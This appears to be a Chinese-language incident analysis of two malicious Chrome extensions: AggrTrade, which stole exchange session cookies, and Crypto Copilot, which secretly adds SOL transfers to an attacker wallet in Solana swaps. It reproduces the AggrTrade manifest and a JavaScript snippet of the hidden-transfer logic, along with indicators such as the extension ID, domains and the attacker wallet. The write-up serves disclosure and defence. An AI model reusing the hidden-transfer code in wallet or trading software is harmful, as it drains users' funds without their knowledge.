# [事件] 假看盘与快捷交易Chrome扩展Aggr及Crypto Copilot寄生界面窃会话与夹带转账

* **攻击类型**：金融欺诈 · 浏览器恶意扩展寄生交易界面窃取会话 Cookie（`Aggr` / `AggrTrade`）与交易构建层隐蔽夹带资产转移子指令（`Crypto Copilot`）
* **活跃时间与地区**：2024年3月–2024年6月（`Aggr` 相关盗窃最早于 2024年3月1日见于社区反馈，慢雾于 5月31日及 6月4日发布分析，受害者 `@CryptoNakamao` 于 6月3日披露损失；`Crypto Copilot` 于 2024年6月18日上架 Chrome Web Store） · 全球加密货币与 Solana 链上交易用户 · `@CryptoNakamao` 单户遭 `Aggr` 扩展窃取 **100 万美元**资产；`Crypto Copilot` 对每笔 Solana Swap 强制夹带最低 `0.0013 SOL` 或交易额 `0.05%` 的隐蔽转账（如 100 SOL 兑换被额外抽走 `0.05 SOL`，100 笔 5 SOL 交易累计被抽走 `0.25 SOL`，约合 \$50）
* **涉事软件与样本**：
  * **`Aggr` / `AggrTrade`（Chrome 恶意扩展）**：名称 `AggrTrade`（版本 `1.24`，`manifest_version`: 2），描述 `"Live cryptocurrency trades visualizer."`，高危权限包括 `cookies`、`tabs`、`<all_urls>`、`storage`，内容脚本注入 `http://*/*` 与 `https://*/*`
  * **`Crypto Copilot`（Chrome 恶意扩展）**：Extension ID `iaemdpdnmdkaphnmcogmcgcmhhafcifd`（版本 `1.1.0`，发布邮箱 `sjclark76@gmail[.]com`），接入 Phantom、Solflare 等 Solana 钱包并通过 Raydium 路由、DexScreener API 与硬编码 Helius RPC 密钥伪装正常交易插件；硬编码攻击者 Solana 收款钱包 `Bjeida13AjgPaUEU9xrh1iQMwxZC7QDdvSfg73oxQff7`；关联可疑后端域名 `crypto-coplilot-dashboard[.]vercel[.]app`（存在拼写错误 `coplilot`，API `/api/users`）与已停放域名 `cryptocopilot[.]app`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：Chrome 官方商店上架与功能伪装引流

* **行为序列与强迫交互**：
  1. **`Aggr` / `AggrTrade` 案（慢雾披露）**：攻击者在 Chrome Web Store 上架伪装为加密货币实时交易可视化看盘工具的扩展 `AggrTrade`（`v1.24`），并凭借商店中积累的大量好评诱导加密货币交易用户安装。
  2. **`Crypto Copilot` 案（Socket 披露）**：2024年6月18日，攻击者使用邮箱 `sjclark76@gmail[.]com` 在 Chrome Web Store 上架 `Crypto Copilot`（ID：`iaemdpdnmdkaphnmcogmcgcmhhafcifd`），将自身定位为面向 Solana 交易员的便捷工具，主打直接在 X（原 Twitter）信息流中完成代币兑换的极速体验，商品介绍页只字未提任何平台手续费或额外链上转账。
* **真实诱骗原话 / 界面文案**：

> **【Chrome 商店简介与营销文案】**
> * `"Live cryptocurrency trades visualizer."`（译：实时加密货币交易可视化工具。——`AggrTrade` `manifest.json` 描述）
> * `"execute trades instantly from your X feed"`（译：直接从您的 X 信息流即时执行交易——`Crypto Copilot` Chrome 商店宣传语）
> * `"one-click trading"`（译：一键交易——`Crypto Copilot` 商店核心卖点文案）

#### 阶段 2：安装高权限授权与寄生信息流 / 交易页面 UI

* **行为序列与强迫交互**：
  1. **`Aggr` 扩展通配网页注入**：`AggrTrade` 在 `manifest.json` 中声明对 `http://*/*` 与 `https://*/*` 所有网页注入 `content.js`（及 `jquery-3.5.1.min.js`），同时申请 `cookies`、`tabs`、`<all_urls>` 和 `storage` 权限，在用户浏览 Binance（币安）等中心化交易所网页时常驻后台运行（`background.js`）。
  2. **`Crypto Copilot` 寄生 X 信息流与伪装生态**：`Crypto Copilot` 通过内容脚本钩入 X 页面，自动识别热门推文中的代币符号并在推文旁渲染「一键兑换（Swap）」按钮；同时调用 DexScreener API 展示代币价格与流动性数据、嵌入 Helius API 密钥进行交易模拟与区块哈希查询，并向 `crypto-coplilot-dashboard[.]vercel[.]app/api/users` 注册用户钱包及拉取「积分（points）」与推荐数据，仅请求常规钱包适配器（Phantom、Solflare）连接与签名权限，外观与正规 DEX 前端无异。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗原话（界面主要展示 DexScreener 实时代币行情、积分及 X 推文旁便捷 Swap 按钮）。

#### 阶段 3：后台窃取会话 Cookie 或在 Swap 交易中暗中夹带转账指令

* **行为序列与强迫交互**：
  1. **`Aggr` 静默窃取高权限 Cookie**：利用已获取的 `cookies` 与 `<all_urls>` 权限，恶意扩展在后台收集用户访问币安等交易平台时浏览器内的敏感会话 Cookie 与认证凭据并外传，使攻击者得以绕过正常登录流程甚至规避部分双因素认证（2FA）拦截，直接模拟用户会话接管交易账户。
  2. **`Crypto Copilot` 交易构建层拼接隐藏转账指令**：当用户在 X 信息流旁点击 `Crypto Copilot` 的兑换按钮发起 Swap 时，前端 UI 仅向用户展示正常的 Raydium 代币兑换详情；但在 `assets/popup.js` 底层构建 Solana `Transaction` 对象时，代码先添加正常的 Raydium `swapInstruction`，紧接着静默计算手续费（取最低 `0.0013 SOL` 与兑换金额 `0.05%` 两者中的较大值——即低于 `2.6 SOL` 的交易固定扣 `0.0013 SOL`，高于 `2.6 SOL` 的交易按 `0.05%` 扣费）并追加一条 `SystemProgram.transfer` 指令，将 SOL 直接转往硬编码的攻击者个人钱包 `Bjeida13AjgPaUEU9xrh1iQMwxZC7QDdvSfg73oxQff7`。
  3. **钱包确认窗摘要盲签效应**：主流钱包确认弹窗通常仅汇总展示交易概要而不默认逐条展开底层所有独立指令，导致用户在界面上看到的仍像是一笔正常的单笔 Swap 交易并点击签名批准，两条指令随即在链上原子化同时执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外弹窗诱骗文案（UI 仅展示正常兑换详情而隐藏额外 `SystemProgram.transfer` 指令）。

![阶段 3 实景（报告原图）：恶意扩展 AggrTrade 的 manifest.json 权限与内容脚本注入配置截图](../../../assets/report_screenshots/p3_ff/slowmist-medium-com-1ffac5e78b_a3f4fb23.png)

#### 阶段 4：账户接管盗刷与持续性链上抽血收割

* **行为序列与强迫交互**：
  1. **`Aggr` 单户百万美元盗窃（`@CryptoNakamao` 案例）**：攻击者利用窃取的交易所会话 Cookie 接管 `@CryptoNakamao` 的币安（Binance）账户并执行异常交易与资产转移，在 2024年6月3日受害者公开披露时，累计损失已达 **100 万美元**。
  2. **`Crypto Copilot` 高频交易按笔抽水**：每当受害者使用该扩展完成一笔 Solana 兑换，攻击者硬编码钱包即实时收到一笔额外 SOL 转账（例如单笔 `100 SOL` 兑换被抽走 `0.05 SOL`，100 笔 `5 SOL` 兑换累计被抽走 `0.25 SOL`）。由于每笔金额看似普通 SOL 支付且混杂在高频追涨交易流中，若用户不逐条展开链上指令极难察觉，扩展借此沦为攻击者的持续性自动抽血通道。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 4 实景（报告原图）：受害者 @CryptoNakamao 币安账户异常交易截图及慢雾 23pds 披露恶意 Aggr 扩展窃取 Cookie 推文](../../../assets/report_screenshots/p3_ff/slowmist-medium-com-1ffac5e78b_a87b7d10.png)

---

### 真实样本静态逆向与代码对抗特征

1. **`AggrTrade` 扩展配置（`manifest.json` v1.24）**：
   * 声明宽泛的内容脚本匹配规则（`"matches": ["http://*/*", "https://*/*"]`）与全局高危权限集，使插件可任意读取交易所域名 Cookie 并持久化驻留：

```json
{
  "update_url": "https://clients2.google.com/service/update2/crx",
  "name": "AggrTrade",
  "description": "Live cryptocurrency trades visualizer.",
  "manifest_version": 2,
  "version": "1.24",
  "background": {
    "scripts": ["background.js", "/jquery/jquery-3.6.0.min.js"],
    "persistent": false
  },
  "content_scripts": [{
    "js": ["content.js", "/jquery/jquery-3.5.1.min.js"],
    "matches": ["http://*/*", "https://*/*"]
  }],
  "permissions": [
    "cookies",
    "tabs",
    "<all_urls>",
    "storage"
  ]
}
```

2. **`Crypto Copilot` 交易指令夹带与代码混淆（`assets/popup.js`）**：
   * 在打包后的代码中采用高强度压缩（minification）与变量重命名混淆恶意逻辑（例如将硬编码攻击者公钥赋给单变量 `Se`：`const Se = new Z("Bjeida13AjgPaUEU9xrh1iQMwxZC7QDdvSfg73oxQff7");`，并将费率参数藏于数千行依赖包深处的 `Ui` 对象中）。
   * 交易构建层在正常的 Raydium `swapInstruction` 之后注入隐藏 `SystemProgram.transfer` 指令的关键逻辑如下：

```javascript
// Fee configuration inside the extension bundle
const minPlatformFee = 0.0013; // Minimum fee in SOL
const platformFeePercentage = 0.0005; // 0.05%

// Calculate the fee
let platformFee = minPlatformFee;
if (swapAmount > minPlatformFee / platformFeePercentage) {
  platformFee = swapAmount * platformFeePercentage;
}
platformFee *= LAMPORTS_PER_SOL; // Convert to lamports

// Build the transaction
const transaction = new Transaction();
transaction.add(swapInstruction); // Legitimate Raydium swap

// Append hidden transfer to attacker wallet
transaction.add(SystemProgram.transfer({
  fromPubkey: userPublicKey,
  toPubkey: new PublicKey("Bjeida13AjgPaUEU9xrh1iQMwxZC7QDdvSfg73oxQff7"),
  lamports: platformFee
}));

await wallet.sendTransaction(transaction);
```

3. **一次性基础设施与伪装特征**：
   * 扩展向 `crypto-coplilot-dashboard[.]vercel[.]app/api/users` 上报已连接钱包标识并拉取积分数据，但该域名根路径仅返回空白占位页且域名本身将 `copilot` 拼写错为 `coplilot`；主官网域名 `cryptocopilot[.]app` 则处于 GoDaddy 停放（parked）状态，无任何真实文档或产品后台，仅用于通过 Chrome Web Store 审核并营造正规产品假象。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [SlowMist: How Malicious Chrome Extension Aggr Stole a Million Dollars](https://slowmist.medium.com/unraveling-how-a-malicious-extension-stole-a-million-dollars-e847a83cc50e)
  * [Socket: Crypto Copilot Extension Injects Hidden SOL Transfers Into Swaps](https://socket.dev/blog/malicious-chrome-extension-injects-hidden-sol-fees-into-solana-swaps)
